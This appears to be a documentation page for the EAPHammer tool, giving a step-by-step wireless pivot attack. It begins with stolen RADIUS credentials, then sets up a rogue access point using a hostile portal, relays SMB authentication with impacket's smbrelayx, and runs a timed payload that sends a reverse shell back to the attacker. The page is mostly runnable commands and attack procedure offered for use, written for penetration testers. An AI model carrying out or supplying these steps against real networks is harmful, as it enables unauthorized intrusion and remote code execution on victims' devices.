Before you begin the attack, make sure you have the following:

1. RADIUS creds for a number of victim devices (see [Considerations When Attacking WPA2-EAP Networks](Considerations-When-Attacking-WPA2-EAP-Networks))
2. Two network interfaces: we will call these **Interface A** and **Interface B**.

**Step 1**  - Connect to the target network using **Interface A**

**Step 2** - Use the payload_generator to generate a timed payload to execute on the victim. If your payload is a reverse shell, make sure to configure it so that it connects back to **Interface A**.
```
./payload_generator --delay DELAY_IN_SECONDS --command COMMAND --args ARGS
```
**Step 3** - Execute a Hostile Portal Attack using EAPHammer, making sure to add the --pivot flag as shown below. Make sure to use **Interface B** to execute the attack.
```
./eaphammer -i wlan0 --essid EvilCorp --channel 3 --hostile-portal --pivot
```
**Step 4** - After at least two victims have connected to your rogue access point, start your SMB Relay server as shown below. The following example uses [impacket's](https://github.com/SecureAuthCorp/impacket) smbrelayx script, but you can realistically use any SMB Relay server you want. MultiRelay (which is part of [Responder](https://github.com/lgandx/Responder)) and [snarf.js](https://github.com/purpleteam/snarf) are both solid choices. The SMB Relay server should be configured to listen on **Interface B** and to execute the timed payload you created in Step 2 when the attack succeeds. The target of the attack should be the IP address of one of the devices that are connected to your rogue access point.
```
smbrelayx.py -h TARGET_IP -c TIMED_PAYLOAD
```
**Step 5** - When your SMB Relay script executes, shutdown EAPHammer by pressing the Enter key on your keyboard.

**Step 6** - Wait for the timed payload to execute and send a reverse shell back to **Interface A**.